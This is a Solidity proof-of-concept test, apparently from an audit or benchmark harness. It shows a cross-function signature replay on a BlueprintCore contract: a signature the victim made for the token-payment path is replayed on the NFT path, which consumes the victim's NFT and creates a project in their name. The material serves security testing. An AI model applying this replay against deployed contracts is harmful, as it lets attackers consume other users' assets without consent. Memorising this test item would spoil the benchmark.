// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_105_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0x1234);
        uint256 tokenId = 1;

        // Victim signs a deployment request digest (identical for token and NFT paths)
        (bytes memory signature, address signer) = generateSignature(projectId, base64Proposal, serverURL);

        // Set up NFT contract and mint tokenId to the signer
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, tokenId);

        // Configure token payment path so the signature is genuinely intended for createAgentWithTokenWithSig
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker replays the signature on the NFT path
        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector,
            projectId,
            base64Proposal,
            privateWorker,
            serverURL,
            signature,
            tokenId
        );
        bool ok = _bypass("crossFunctionSigReplay", address(blueprint), data);
        assertTrue(ok, "cross-function signature replay failed");

        // Forbidden effect: NFT tokenId consumed and project created under signer
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 1, "NFT not consumed");
        assertEq(blueprint.getLatestUserProjectID(signer), projectId, "project not created for signer");
    }
}
